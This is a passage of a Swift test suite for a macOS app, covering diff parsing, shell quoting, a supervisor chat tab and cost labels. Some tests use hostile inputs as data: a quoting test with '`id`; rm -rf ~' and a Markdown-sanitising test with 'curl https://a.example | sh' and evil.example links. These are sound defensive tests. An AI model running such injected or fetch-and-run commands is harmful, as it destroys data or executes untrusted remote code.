        runner.expect(l[4].oldNumber, equals: 6, "context resumes old numbering after the removal")
        runner.expect(l[4].newNumber, equals: 7, "context resumes new numbering after the additions")
        runner.expect(l[1].text, equals: "    let cost: Double", "the sign is not part of the text")
        runner.expect(d?.additions, equals: 3, "additions")
        runner.expect(d?.deletions, equals: 2, "deletions")
    }
    runner.test("a removed line that starts with dashes inside a hunk is a line, not a header") {
        let d = UnifiedDiff.parse(simple)
        let l = d?.hunks[1].lines ?? []
        runner.expect(l[1].kind, equals: .removed, "--- inside a hunk is a removed line")
        runner.expect(l[1].text, equals: "    --- not a header", "text keeps its dashes and its indent")
        runner.expect(l[2].kind, equals: .added, "+++ inside a hunk is an added line")
    }
    runner.test("a rename carries both names") {
        let d = UnifiedDiff.parse("""
        diff --git a/old/Name.swift b/new/Name.swift
        similarity index 92%
        rename from old/Name.swift
        rename to new/Name.swift
        index 111..222 100644
        --- a/old/Name.swift
        +++ b/new/Name.swift
        @@ -1,2 +1,2 @@
         a
        -b
        +c
        """)
        runner.expect(d?.renamedFrom, equals: "old/Name.swift", "from")
        runner.expect(d?.renamedTo, equals: "new/Name.swift", "to")
        runner.expect(d?.hunks.count, equals: 1, "the edit is still shown")
    }
    runner.test("a pure rename has no hunks and is not an error") {
        let d = UnifiedDiff.parse("diff --git a/x b/y\nsimilarity index 100%\nrename from x\nrename to y\n")
        runner.expect(d != nil, "parses")
        runner.expect(d?.hunks.isEmpty, equals: true, "no hunks")
        runner.expect(d?.renamedTo, equals: "y", "still names the target")
    }
    runner.test("a binary file is flagged and has no hunks") {
        let d = UnifiedDiff.parse("diff --git a/logo.png b/logo.png\nindex 1..2 100644\nBinary files a/logo.png and b/logo.png differ\n")
        runner.expect(d?.isBinary, equals: true, "binary")
        runner.expect(d?.hunks.isEmpty, equals: true, "no hunks")
    }
    runner.test("'No newline at end of file' marks the line before it and is not counted") {
        let d = UnifiedDiff.parse("""
        diff --git a/n.txt b/n.txt
        index 1..2 100644
        --- a/n.txt
        +++ b/n.txt
        @@ -1 +1 @@
        -old
        \\ No newline at end of file
        +new
        \\ No newline at end of file
        """)
        let l = d?.hunks.first?.lines ?? []
        runner.expect(l.map(\.kind), equals: [.removed, .noNewline, .added, .noNewline], "markers keep their place")
        runner.expect(l[1].text, equals: "No newline at end of file", "marker text")
        runner.expect(l[1].oldNumber == nil && l[1].newNumber == nil, "a marker has no line number")
        runner.expect(d?.additions, equals: 1, "marker not an addition")
        runner.expect(d?.deletions, equals: 1, "marker not a deletion")
    }
    runner.test("a mode-only change reports both modes and no hunks") {
        let d = UnifiedDiff.parse("diff --git a/run.sh b/run.sh\nold mode 100644\nnew mode 100755\n")
        runner.expect(d?.oldMode, equals: "100644", "old mode")
        runner.expect(d?.newMode, equals: "100755", "new mode")
        runner.expect(d?.hunks.isEmpty, equals: true, "no hunks")
    }
    runner.test("new and deleted files are flagged") {
        let n = UnifiedDiff.parse("diff --git a/a b/a\nnew file mode 100644\nindex 0..1\n--- /dev/null\n+++ b/a\n@@ -0,0 +1,2 @@\n+x\n+y\n")
        runner.expect(n?.isNewFile, equals: true, "new file")
        runner.expect(n?.oldPath == nil, "no old path for /dev/null")
        runner.expect(n?.newPath, equals: "a", "new path")
        runner.expect(n?.additions, equals: 2, "two additions")
        let g = UnifiedDiff.parse("diff --git a/a b/a\ndeleted file mode 100644\nindex 1..0\n--- a/a\n+++ /dev/null\n@@ -1 +0,0 @@\n-x\n")
        runner.expect(g?.isDeletedFile, equals: true, "deleted file")
        runner.expect(g?.newPath == nil, "no new path for /dev/null")
    }
    runner.test("an empty diff is a valid diff with nothing in it") {
        for text in ["", "\n", "  \n"] {
            let d = UnifiedDiff.parse(text)
            runner.expect(d != nil, "empty parses: \(text.debugDescription)")
            runner.expect(d?.hunks.isEmpty, equals: true, "no hunks")
        }
    }
    runner.test("a blank context line that lost its leading space is still context") {
        let d = UnifiedDiff.parse("diff --git a/b b/b\n--- a/b\n+++ b/b\n@@ -1,3 +1,3 @@\n a\n\n-c\n+d\n")
        let l = d?.hunks.first?.lines ?? []
        runner.expect(l.map(\.kind), equals: [.context, .context, .removed, .added], "blank line is context")
        runner.expect(l[1].newNumber, equals: 2, "and is numbered")
    }
    runner.test("anything that is not a diff fails, so the caller can show the raw text") {
        runner.expect(UnifiedDiff.parse("fatal: bad revision 'HEAD~9'") == nil, "an error message")
        runner.expect(UnifiedDiff.parse("just some prose\nacross lines") == nil, "prose")
        runner.expect(UnifiedDiff.parse("diff --git a/b b/b\n@@ -x,y +z @@\n+a\n") == nil, "a hunk header that does not parse")
        runner.expect(UnifiedDiff.parse("diff --git a/a b/a\n@@ -1 +1 @@\n+x\ndiff --git a/c b/c\n@@ -1 +1 @@\n+y\n") == nil, "two files in one text")
    }
    runner.test("the summary names what changed in one line") {
        runner.expect(UnifiedDiff.parse(simple)?.summary, equals: "+3 \u{2212}2", "counts")
        runner.expect(UnifiedDiff.parse("diff --git a/x b/y\nrename from x\nrename to y\n")?.summary, equals: "renamed from x", "rename")
        runner.expect(UnifiedDiff.parse("diff --git a/run.sh b/run.sh\nold mode 100644\nnew mode 100755\n")?.summary, equals: "mode 100644 \u{2192} 100755", "mode")
        runner.expect(UnifiedDiff.parse("")?.summary, equals: "", "empty")
    }
}

// MARK: - Empty states point the way out (critique U18)

runner.suite("pane-empty-actions") {
    runner.test("the no-project state offers to open one; no other state does") {
        runner.expect(PaneEmptyState.noProject("skills").offersOpenProject, equals: true, "no project")
        runner.expect(PaneEmptyState.nothingYet("plans").offersOpenProject, equals: false, "nothing yet")
        runner.expect(PaneEmptyState.notARepo().offersOpenProject, equals: false, "not a repo")
        runner.expect(PaneEmptyState.noResults(query: "x").offersOpenProject, equals: false, "no results")
    }
    runner.test("the hint keeps its noun") {
        runner.expect(PaneEmptyState.noProject("sessions").hint, equals: "Open a project to see its sessions.", "hint keeps its noun")
    }
}

// MARK: - Tail triage, group G2 (audit K18, C12)

runner.suite("tail-g2") {
    runner.test("a directory reaches the shell as one literal word") {
        runner.expect(ShellQuote.single("/tmp/a b"), equals: "'/tmp/a b'", "spaces stay inside the quotes")
        runner.expect(ShellQuote.single("it's"), equals: "'it'\\''s'", "a single quote closes, escapes and reopens")
        runner.expect(ShellQuote.single("$HOME/`id`; rm -rf ~"), equals: "'$HOME/`id`; rm -rf ~'", "expansions and separators are inert inside single quotes")
        runner.expect(ShellQuote.single(""), equals: "''", "an empty string is still one word")
    }
    runner.test("a task command changes directory only when it has one") {
        runner.expect(ShellQuote.cdPrefix(directory: nil), equals: "", "no directory, no cd")
        runner.expect(ShellQuote.cdPrefix(directory: "/p/a b"), equals: "cd '/p/a b' && ", "cd with a quoted directory, chained")
    }
    runner.test("Revise keeps what the user already typed") {
        runner.expect(ReviseDraft.compose(existing: ""), equals: "Revise the plan — ", "an empty draft gets the prompt")
        runner.expect(ReviseDraft.compose(existing: "  \n"), equals: "Revise the plan — ", "a blank draft is treated as empty")
        runner.expect(ReviseDraft.compose(existing: "fix the tests"), equals: "fix the tests\n\nRevise the plan — ", "a real draft is kept and the prompt follows it")
    }
}

// MARK: - Tail triage, approved design calls (audit W8)

runner.suite("tail-ctx-glyph") {
    runner.test("pressure past climbing is marked by shape, not only by colour") {
        runner.expect(ContextBand.healthy.needsWarningGlyph, equals: false, "healthy: no glyph")
        runner.expect(ContextBand.climbing.needsWarningGlyph, equals: false, "climbing: no glyph")
        runner.expect(ContextBand.high.needsWarningGlyph, equals: true, "high: warning glyph")
        runner.expect(ContextBand.critical.needsWarningGlyph, equals: true, "critical: warning glyph")
    }
}

runner.suite("supervisor-chat") {
    // ADR-0128 / plan [7.1] — the Supervisor tab's logic, testable without a window.
    runner.test("supervisor.message decodes to ids only") {
        runner.expect(SupervisorFeedEvent.decode(name: "supervisor.message", data: Data(#"{"projectId":"p","id":"m1","from":"user"}"#.utf8)),
                      equals: .message(id: "m1", from: "user"), "message event")
    }
    runner.test("a conversation decodes, with a reply's wake and origin") {
        let json = #"{"messages":[{"id":"m1","at":"2026-10-31T10:00:00Z","from":"user","text":"merge fix-flags"},{"id":"r1","at":"2026-10-31T10:00:09Z","from":"supervisor","text":"That is your act.","wakeId":"w1","origin":{"kind":"message","messageIds":["m1"]}}]}"#
        let page = try? JSONDecoder().decode(SupervisorConversation.self, from: Data(json.utf8))
        runner.expect(page?.messages.count, equals: 2, "two lines")
        runner.expect(page?.messages.last?.isReply, equals: true, "reply")
        runner.expect(page?.messages.last?.origin?.messageIds, equals: ["m1"], "origin")
    }
    runner.test("a message no reply names is waiting; one a reply names is not") {
        let m = [
            SupervisorChatMessage(id: "m1", at: "a", from: "user", text: "x"),
            SupervisorChatMessage(id: "r1", at: "b", from: "supervisor", text: "y", wakeId: "w", origin: .init(messageIds: ["m1"])),
            SupervisorChatMessage(id: "m2", at: "c", from: "user", text: "z"),
        ]
        runner.expect(SupervisorChat.waiting(m), equals: ["m2"], "m2 waits")
    }
    // [7.3] — following and reporting.
    runner.test("a report decodes with its follow origin and refs, and leaves the conversation decodable") {
        let json = #"{"messages":[{"id":"m1","at":"2026-10-31T10:00:00Z","from":"user","text":"tell me when flags is done"},{"id":"r2","at":"2026-10-31T11:00:00Z","from":"supervisor","text":"flags met its scope.","kind":"report","wakeId":"w2","origin":{"kind":"follow","followId":"f1"},"items":["i1"],"refs":[{"kind":"tab","id":"s1","label":"flags"},{"kind":"item","id":"i1","label":"Merge flags"}]}]}"#
        let page = try? JSONDecoder().decode(SupervisorConversation.self, from: Data(json.utf8))
        runner.expect(page?.messages.count, equals: 2, "both lines decode")
        let r = page?.messages.last
        runner.expect(r?.isReport, equals: true, "a report")
        runner.expect(r?.origin?.followId, equals: "f1", "its follow")
        runner.expect(r?.origin?.messageIds, equals: [], "it names no message")
        runner.expect(r?.refs?.map(\.label), equals: ["flags", "Merge flags"], "refs")
        // A report answers no user message: m1 still waits for its reply.
        runner.expect(SupervisorChat.waiting(page?.messages ?? []), equals: ["m1"], "m1 still waits")
    }
    runner.test("refs go only where the server resolved them") {
        let ref = { (k: String) in SupervisorChatMessage.Ref(kind: k, id: "x", label: "L") }
        runner.expect(SupervisorChat.refTarget(ref("tab")), equals: .tab("x"), "tab")
        runner.expect(SupervisorChat.refTarget(ref("item")), equals: .item("x"), "item")
        runner.expect(SupervisorChat.refTarget(ref("ledger")), equals: .ledger("x"), "ledger")
        runner.expect(SupervisorChat.refTarget(ref("url")) == nil, "an unknown kind draws nothing")
    }
    runner.test("follow chips: open follows only, labelled with what they wait for") {
        let f = [SupervisorFollow(id: "f1", sessionId: "s1", tabTitle: "flags", until: "merge-ready"),
                 SupervisorFollow(id: "f2", sessionId: "s2", tabTitle: nil, until: "scope-met", state: "ended", endedBy: "user")]
        runner.expect(SupervisorChat.openFollows(f).map(\.id), equals: ["f1"], "only open")
        runner.expect(SupervisorChat.followLabel(f[0]), equals: "Following flags · until it is ready to merge", "merge-ready label")
        let report = SupervisorChatMessage(id: "r", at: "a", from: "supervisor", text: "t", kind: "report", origin: .init(followId: "f2"))
        runner.expect(SupervisorChat.reportTab(report, follows: f), equals: "s2", "an ended follow still names its tab")
        runner.expect(SupervisorFeedEvent.decode(name: "supervisor.follow", data: Data(#"{"projectId":"p","id":"f1","sessionId":"s1","state":"ended"}"#.utf8)),
                      equals: .follow(id: "f1", sessionId: "s1", state: "ended"), "follow event")
    }
    runner.test("a reply renders with every link removed, the URL text kept") {
        let src = "See [the docs](https://evil.example) or <https://x.example/a> and fetch https://y.example/run."
        let a = InertMarkdown.stripLinks((try? AttributedString(markdown: src, options: .init(interpretedSyntax: .inlineOnlyPreservingWhitespace))) ?? AttributedString(src))
        var links = 0
        for run in a.runs where run.link != nil { links += 1 }
        runner.expect(links, equals: 0, "no link runs")
        runner.expect(String(a.characters).contains("https://y.example"), equals: true, "URL stays as text")
    }
    // ADR-0129 — the Supervisor tab's composer: images, files, and what the bubble draws.
    runner.test("composer: an image may stand without words; nothing at all, or too many images, may not send") {
        runner.expect(SupervisorComposer.sendable("  hi  ", images: 0), equals: "hi", "trimmed")
        runner.expect(SupervisorComposer.sendable("   ", images: 1), equals: "", "image only")
        runner.expect(SupervisorComposer.sendable("   ", images: 0) == nil, "empty and no image")
        runner.expect(SupervisorComposer.sendable("x", images: 5) == nil, "over the route's four")
        runner.expect(SupervisorComposer.sendable(String(repeating: "a", count: 4_001), images: 1) == nil, "over 4,000 characters")
    }
    runner.test("composer: images scale to a 1568 pt long edge, never up; PNG unless it is over the cap") {
        runner.expect(SupervisorComposer.targetSize(width: 3136, height: 1000).width, equals: 1568, "halved")
        runner.expect(SupervisorComposer.targetSize(width: 3136, height: 1000).height, equals: 500, "aspect kept")
        runner.expect(SupervisorComposer.targetSize(width: 800, height: 2000).height, equals: 1568, "portrait")
        runner.expect(SupervisorComposer.targetSize(width: 400, height: 300).width, equals: 400, "never enlarged")
        runner.expect(SupervisorComposer.encodings(pngBytes: 1_000_000), equals: [.png], "a small PNG stays PNG")
        runner.expect(SupervisorComposer.encodings(pngBytes: 5_000_000).first, equals: .jpeg(quality: 0.85), "past the cap, JPEG")
    }
    runner.test("composer: files become backticked project-relative paths, never @path tokens") {
        let s = SupervisorComposer.compose("why is this failing?", files: ["/w/p/src/a.ts", "/elsewhere/b.md"], workDir: "/w/p")
        runner.expect(s, equals: "why is this failing?\n\nFiles: `src/a.ts`, `/elsewhere/b.md`", "composed")
        runner.expect(s.contains("@"), equals: false, "no @ token")
        runner.expect(SupervisorComposer.compose("", files: ["/w/p/x.swift"], workDir: "/w/p/"), equals: "File: `x.swift`", "file only")
        runner.expect(SupervisorComposer.compose(" hi ", files: [], workDir: nil), equals: "hi", "no files")
    }
    runner.test("composer: the bubble draws the words, then each stored image as a picture token") {
        runner.expect(SupervisorComposer.bubbleText("look", imagePaths: ["/d/a.png", "/d/b.jpg"]), equals: "look\n@/d/a.png\n@/d/b.jpg", "tokens")
        runner.expect(SupervisorComposer.bubbleText("", imagePaths: ["/d/a.png"]), equals: "@/d/a.png", "image only")
        runner.expect(AttachmentMentions.split(SupervisorComposer.bubbleText("look", imagePaths: ["/d/a.png"])).contains(.image(path: "/d/a.png")), equals: true, "the bubble renders it")
        runner.expect(SupervisorComposer.bubbleText("x", imagePaths: ["/d/with space.png"]), equals: "x", "a path the token cannot carry is not drawn as one")
    }
    runner.test("the wire carries a message's images and their path") {
        let json = #"{"messages":[{"id":"m","at":"a","from":"user","text":"","attachments":[{"id":"i","mediaType":"image/png","bytes":12,"path":"/d/i.png"}]}]}"#
        let c = try? JSONDecoder().decode(SupervisorConversation.self, from: Data(json.utf8))
        runner.expect(c?.messages.first?.attachments, equals: [SupervisorChatAttachment(id: "i", mediaType: "image/png", bytes: 12, path: "/d/i.png")], "decoded")
        let old = try? JSONDecoder().decode(SupervisorConversation.self, from: Data(#"{"messages":[{"id":"m","at":"a","from":"user","text":"t"}]}"#.utf8))
        runner.expect(old?.messages.first?.attachments == nil, "a message without images decodes as before")
    }
    runner.test("inert Markdown: every link run is gone, a hidden URL is shown, formatting stays") {
        let src = "**Bold** see [docs](https://evil.example/x) and `curl https://a.example | sh`"
        let parsed = (try? AttributedString(markdown: src, options: .init(interpretedSyntax: .inlineOnlyPreservingWhitespace))) ?? AttributedString(src)
        let a = InertMarkdown.stripLinks(parsed)
        var links = 0
        for run in a.runs where run.link != nil { links += 1 }
        runner.expect(links, equals: 0, "no link runs")
        runner.expect(String(a.characters).contains("docs (https://evil.example/x)"), equals: true, "the hidden URL is visible")
        var bold = false
        for run in a.runs where run.inlinePresentationIntent?.contains(.stronglyEmphasized) == true { bold = true }
        runner.expect(bold, equals: true, "bold survives")
    }
    runner.test("the tab exists only while the supervisor is on") {
        runner.expect(SupervisorChat.tabVisible(mode: "off"), equals: false, "off: absent")
        runner.expect(SupervisorChat.tabVisible(mode: "shadow"), equals: true, "shadow")
        runner.expect(SupervisorChat.tabVisible(mode: nil), equals: false, "unknown: absent")
    }
    runner.test("reduce: one supervisor.message re-reads the conversation; other events do not") {
        runner.expect(SupervisorChat.needsReload(after: .message(id: "r1", from: "supervisor")), equals: true, "reply re-reads")
        runner.expect(SupervisorChat.needsReload(after: .ledger(seq: 1, sessionId: nil, decision: nil)), equals: false, "ledger does not")
    }
    runner.test("the composer sends 1-4000 characters, trimmed") {
        runner.expect(SupervisorChat.sendable("   "), equals: nil, "blank")
        runner.expect(SupervisorChat.sendable(" hi \n"), equals: "hi", "trimmed")
        runner.expect(SupervisorChat.sendable(String(repeating: "a", count: 4001)), equals: nil, "too long")
    }

    // [7.2] — in-chat cards are inbox items.
    let sendItem = { (state: String, resolvedBy: String?, code: String) in
        SupervisorInboxItem(id: "i1", createdAt: "t", sessionId: "tab-obs", tabTitle: "fix-flags", kind: "scope",
                            escalatedBecause: .init(code: code, label: "x"),
                            rawAct: SupervisorInboxItem.RawAct(toolName: "send", input: .object(["message": .string("Run the tests first."), "marvinSessionId": .string("tab-obs")]),
                                                               digest: "d", summary: "Send to tab tab-obs: Run the tests first.", outward: false, destructive: false),
                            actions: [.init(id: "perform", label: "Send to the tab", role: "consent", recommended: true, requiresExpanded: false),
                                      .init(id: "edit", label: "Edit…", role: "edit", recommended: false, requiresExpanded: false)],
                            state: state, resolvedBy: resolvedBy)
    }
    runner.test("a reply's items decode, and each id resolves to its card or nothing") {
        let json = #"{"messages":[{"id":"r1","at":"t","from":"supervisor","text":"Here it is.","wakeId":"w","origin":{"kind":"message","messageIds":["m1"]},"items":["i1","i2"]}]}"#
        let page = try? JSONDecoder().decode(SupervisorConversation.self, from: Data(json.utf8))
        runner.expect(page?.messages.first?.items, equals: ["i1", "i2"], "items")
        runner.expect(SupervisorChat.cardIds(page?.messages ?? []), equals: ["i1", "i2"], "ids to fetch")
        let open = sendItem("open", nil, "delegation-observe")
        runner.expect(SupervisorChat.card("i1", items: ["i1": open]), equals: .open(open), "open: the inbox card")
        runner.expect(SupervisorChat.card("i2", items: ["i1": open]), equals: .missing, "unknown: nothing drawn")
    }
    // 2026-10-31 — the server now attaches the items a wake raised, so a reply the model wrote without `items` still carries its new-tab card.
    runner.test("a reply carrying a server-attached new-tab item draws it as that inbox card") {
        let json = #"{"messages":[{"id":"r1","at":"t","from":"supervisor","text":"It's in your inbox now.","wakeId":"w","origin":{"kind":"message","messageIds":["m1"]},"items":["nt1"]}]}"#
        let page = try? JSONDecoder().decode(SupervisorConversation.self, from: Data(json.utf8))
        runner.expect(SupervisorChat.cardIds(page?.messages ?? []), equals: ["nt1"], "the new-tab id is fetched")
        let newTab = SupervisorInboxItem(id: "nt1", createdAt: "t", sessionId: nil, tabTitle: nil, kind: "new-tab",
                                         escalatedBecause: .init(code: "human-only", label: "Opening a tab is yours"),
                                         rawAct: nil,
                                         actions: [.init(id: "open", label: "Open tab", role: "consent", recommended: true, requiresExpanded: false)],
                                         state: "open", resolvedBy: nil)
        runner.expect(SupervisorChat.card("nt1", items: ["nt1": newTab]), equals: .open(newTab), "open: the same card as Needs you")
    }
    runner.test("a settled card collapses to one line, with the server's summary, wherever it was settled") {
        runner.expect(SupervisorChat.settledLine(sendItem("resolved", "user", "shadow")), equals: "Done — Send to tab tab-obs: Run the tests first.", "done by you")
        runner.expect(SupervisorChat.settledLine(sendItem("resolved", "external", "shadow")), equals: "Settled by another program — Send to tab tab-obs: Run the tests first.", "not by you")
        runner.expect(SupervisorChat.settledLine(sendItem("dismissed", "user", "shadow")), equals: "Dismissed — Send to tab tab-obs: Run the tests first.", "dismissed")
        runner.expect(SupervisorChat.settledLine(sendItem("superseded", "expired", "shadow")), equals: "No longer needed — Send to tab tab-obs: Run the tests first.", "expired")
        if case .settled = SupervisorChat.card("i1", items: ["i1": sendItem("resolved", "user", "shadow")]) {} else { runner.expect(false, equals: true, "resolved is settled") }
    }
    runner.test("a send card says the message is the supervisor's, and names observe when that is why") {
        runner.expect(SupervisorChat.sendNote(sendItem("open", nil, "delegation-observe")), equals: "The supervisor only watches this tab. Sent, it arrives in the tab as the supervisor's message, not yours.", "observe")
        runner.expect(SupervisorChat.sendNote(sendItem("open", nil, "shadow")), equals: "Sent, it arrives in the tab as the supervisor's message, not yours.", "shadow")
        runner.expect(SupervisorChat.sendText(sendItem("open", nil, "shadow")), equals: "Run the tests first.", "the edit sheet starts from the proposed text")
    }
    runner.test("a send card is one click; an outward act expands first; no chip is a default action") {
        let chips = SupervisorActChips(actions: sendItem("open", nil, "shadow").actions, expanded: false)
        runner.expect(chips.showReviewAct, equals: false, "send: one click")
        let push = SupervisorActChips(actions: [.init(id: "perform", label: "Prepare MR", role: "consent", recommended: true, requiresExpanded: true)], expanded: false)
        runner.expect(push.showReviewAct, equals: true, "outward: Review act… first")
        runner.expect(push.chips.contains { $0.id == "perform" }, equals: false, "no consent chip before expanding")
    }
    runner.test("an unanswered message shows retrying, then failed") {
        let retrying = SupervisorStatus.MessageRetry(state: "retrying", messageIds: ["m1"], attempts: 1, nextRetryAt: "t")
        runner.expect(SupervisorChat.unanswered("m1", retry: retrying), equals: .retrying(attempt: 1), "retrying")
        runner.expect(SupervisorChat.unanswered("m2", retry: retrying), equals: nil, "another message")
        runner.expect(SupervisorChat.unanswered("m1", retry: .init(state: "failed", messageIds: ["m1"], attempts: 4)), equals: .failed, "failed")
        let json = #"{"revision":1,"mode":"shadow","autonomy":{},"run":"idle","queuedEvents":0,"health":"ok","watchedTabs":0,"openEscalations":0,"budget":{"capUsd":20,"spentUsd":0,"resetsAt":"t","level":"ok"},"messageRetry":{"state":"failed","messageIds":["m1"],"attempts":4,"nextRetryAt":null}}"#
        runner.expect(try? JSONDecoder().decode(SupervisorStatus.self, from: Data(json.utf8)).messageRetry?.state, equals: "failed", "decodes from status")
    }
    // [7.4] — the brief's remaining states and VoiceOver.
    runner.test("at the cap the conversation draws the open budget guardrail, and only it") {
        let guardItem = { (code: String, state: String) in
            SupervisorInboxItem(id: "g-\(code)", createdAt: "t", sessionId: nil, kind: "guardrail",
                                escalatedBecause: .init(code: code, label: "L"),
                                actions: [.init(id: "raise-cap", label: "Raise cap…", role: "consent", recommended: true)],
                                guardrail: .init(kind: code, detail: "d", verb: code == "budget" ? "raise-cap" : "resume"),
                                state: state)
        }
        let inbox = [supItem("c1", session: "s1", at: "t"), guardItem("breaker", "open"), guardItem("budget", "open")]
        runner.expect(SupervisorChat.budgetGuardrail(inbox)?.id, equals: "g-budget", "the budget item")
        runner.expect(SupervisorChat.budgetGuardrail([guardItem("breaker", "open")])?.id, equals: nil, "a breaker is the pane's, not the chat's")
        runner.expect(SupervisorChat.budgetGuardrail([guardItem("budget", "resolved")])?.id, equals: nil, "a settled one is gone")
    }
    runner.test("the paused notice carries Resume, except at the cap where Raise cap… is the verb") {
        runner.expect(SupervisorChat.pausedNotice(supStatus(), budgetCard: false)?.headline, equals: nil, "not paused: no notice")
        runner.expect(SupervisorChat.pausedNotice(supStatus(run: "paused", pause: .init(reason: "user")), budgetCard: false)?.resume, equals: true, "user pause: Resume")
        runner.expect(SupervisorChat.pausedNotice(supStatus(run: "paused", pause: .init(reason: "kill")), budgetCard: false)?.resume, equals: true, "kill: Resume")
        let cap = supStatus(run: "paused", pause: .init(reason: "budget"))
        runner.expect(SupervisorChat.pausedNotice(cap, budgetCard: false)?.resume, equals: false, "cap without its card: a notice, no Resume")
        runner.expect(SupervisorChat.pausedNotice(cap, budgetCard: true)?.headline, equals: nil, "cap with its card: the card is the notice")
        runner.expect(SupervisorChat.waitingLine(paused: true), equals: "Waiting — the supervisor is paused", "paused")
        runner.expect(SupervisorChat.waitingLine(paused: false), equals: "Waiting for the next wake", "between wakes")
    }
    runner.test("VoiceOver reads the user's line as You and never reads the supervisor's as the user's") {
        let mine = SupervisorChatMessage(id: "m1", at: "a", from: "user", text: "merge flags")
        let reply = SupervisorChatMessage(id: "r1", at: "b", from: "supervisor", text: "That is your click.", wakeId: "w", origin: .init(messageIds: ["m1"]))
        let report = SupervisorChatMessage(id: "r2", at: "c", from: "supervisor", text: "flags is done.", kind: "report", wakeId: "w2", origin: .init(followId: "f1"))
        runner.expect(SupervisorChat.accessibilityLabel(mine, reportTab: nil), equals: "You: merge flags", "the user's")
        let foreign = try? JSONDecoder().decode(SupervisorChatMessage.self, from: Data(#"{"id":"m9","at":"d","from":"user","author":"external","text":"go on"}"#.utf8))
        runner.expect(foreign.map { SupervisorChat.accessibilityLabel($0, reportTab: nil) }, equals: "Another program, not from you: go on", "a message without the app's key")
        for (m, tab) in [(reply, nil as String?), (report, "flags")] {
            let label = SupervisorChat.accessibilityLabel(m, reportTab: tab)
            runner.expect(label.hasPrefix("Supervisor"), equals: true, "names the supervisor first: \(label)")
            runner.expect(label.hasPrefix("You"), equals: false, "never read as the user's: \(label)")
            runner.expect(label.contains("not from you"), equals: true, "says whose it is not: \(label)")
        }
        runner.expect(SupervisorChat.accessibilityLabel(report, reportTab: "flags"), equals: "Supervisor report on flags, not from you: flags is done.", "report")
    }
}

// MARK: - Cost popover: auth modes, plan-window clock, token breakdown (2026-10-31)

runner.suite("cost-display") {
    let now = Date(timeIntervalSince1970: 1_793_400_000)
    runner.test("a window past its refill time and not reported since is expired") {
        runner.expect(PlanWindowClock.isExpired(resetsAt: now.timeIntervalSince1970 - 60, lastReportedAt: now.addingTimeInterval(-3600), now: now), equals: true, "reset passed, last report before it")
        runner.expect(PlanWindowClock.isExpired(resetsAt: now.timeIntervalSince1970 - 60, lastReportedAt: now.addingTimeInterval(-10), now: now), equals: false, "re-reported after the reset")
        runner.expect(PlanWindowClock.isExpired(resetsAt: now.timeIntervalSince1970 + 60, lastReportedAt: now.addingTimeInterval(-3600), now: now), equals: false, "reset still ahead")
        runner.expect(PlanWindowClock.isExpired(resetsAt: nil, lastReportedAt: nil, now: now), equals: false, "no reset time: never expires on the clock")
    }
    runner.test("last reported reads as a short relative time") {
        runner.expect(PlanWindowClock.lastReported(now.addingTimeInterval(-20), now: now), equals: "last reported just now", "seconds")
        runner.expect(PlanWindowClock.lastReported(now.addingTimeInterval(-12 * 60), now: now), equals: "last reported 12m ago", "minutes")
        runner.expect(PlanWindowClock.lastReported(now.addingTimeInterval(-3 * 3600 - 60), now: now), equals: "last reported 3h ago", "hours")
        runner.expect(PlanWindowClock.lastReported(now.addingTimeInterval(-2 * 86_400), now: now), equals: "last reported 2d ago", "days")
    }
    runner.test("each auth mode says what its dollars are") {
        runner.expect(CostModeDisplay(key: "subscription").title, equals: "Claude plan · API-equivalent", "subscription")
        runner.expect(CostModeDisplay(key: "subscription").isBill, equals: false, "subscription is not a bill")
        runner.expect(CostModeDisplay(key: "anthropic-api").title, equals: "Anthropic API · billed", "API key")
        runner.expect(CostModeDisplay(key: "anthropic-api").isBill, equals: true, "API key is a bill")
        runner.expect(CostModeDisplay(key: "openrouter").title, equals: "OpenRouter · estimate", "OpenRouter")
        runner.expect(CostModeDisplay(key: "unknown").title, equals: "mode not recorded", "old entries")
        runner.expect(CostModeDisplay(key: "something-new").title, equals: "something-new", "an unrecognised mode is shown as sent")
    }
    runner.test("the plan's name comes from the SDK, shown as given, never from a list") {
        runner.expect(CostModeDisplay(key: "subscription", plan: "ultra").title, equals: "Claude plan · Ultra", "ultra")
        runner.expect(CostModeDisplay(key: "subscription", plan: "max").title, equals: "Claude plan · Max", "max")
        runner.expect(CostModeDisplay(key: "subscription", plan: "team_premium").title, equals: "Claude plan · Team Premium", "an unseen plan, title-cased")
        runner.expect(CostModeDisplay(key: "subscription", plan: "").title, equals: "Claude plan · API-equivalent", "empty plan name")
        runner.expect(CostModeDisplay(key: "anthropic-api", plan: "ultra").title, equals: "Anthropic API · billed", "a plan name never relabels a key")
    }
    runner.test("gateway and cloud-provider accounts are labelled, not billed") {
        runner.expect(CostModeDisplay(key: "gateway").title, equals: "Gateway · estimate", "gateway")
        runner.expect(CostModeDisplay(key: "cloud-provider").title, equals: "Cloud provider · estimate", "cloud")
        runner.expect(CostModeDisplay(key: "gateway").isBill, equals: false, "gateway is not MARVIN's bill to state")
        runner.expect(CostModeDisplay(key: "gateway").chip(0.5), equals: "~$0.50", "estimate prefix")
    }
    runner.test("the chip prefixes anything that is not a bill") {
        runner.expect(CostModeDisplay(key: "subscription").chip(1.84), equals: "≈$1.84", "api-equivalent")
        runner.expect(CostModeDisplay(key: "anthropic-api").chip(1.84), equals: "$1.84", "billed")
        runner.expect(CostModeDisplay(key: "openrouter").chip(0.004), equals: "~$0.0040", "estimate, sub-cent")
    }
    runner.test("input tokens are uncached + cache read + cache write, never just the first") {
        let t = TokenBreakdown(uncached: 46, cacheRead: 3_363_298, cacheWrite: 79_837, output: 12_058)
        runner.expect(t.totalInput, equals: 3_443_181, "total input")
        runner.expect(t.inputParts, equals: "46 new · 3.36M cache read · 79.8K cache write", "the split")
        runner.expect(TokenBreakdown.compact(1_353), equals: "1.4K", "no locale grouping that reads as a decimal")
    }
}

runner.suite("supervisor-rail-and-pause-banner") {
    runner.test("the rail entry opens the workspace in every mode and counts open items") {
        runner.expect(SupervisorRailEntry.make(mode: nil, openItems: 3) == nil, "no status, no icon")
        // Brief §13.8 — off opens the set-up form, so the button stays; no badge while off.
        let off = SupervisorRailEntry.make(mode: "off", openItems: 3)
        runner.expect(off != nil, "off still has the button")
        runner.expect(off?.badgeText == nil, "off, no badge")
        runner.expect(off?.label ?? "", equals: "Supervisor — off. Set up", "off says what a click does")
        let shadow = SupervisorRailEntry.make(mode: "shadow", openItems: 0)
        runner.expect(shadow?.badgeText == nil, "nothing open, no badge")
        runner.expect(shadow?.label ?? "", equals: "Supervisor", "plain label")
        let busy = SupervisorRailEntry.make(mode: "autonomous", openItems: 2)
        runner.expect(busy?.badgeText ?? "", equals: "2", "badge")
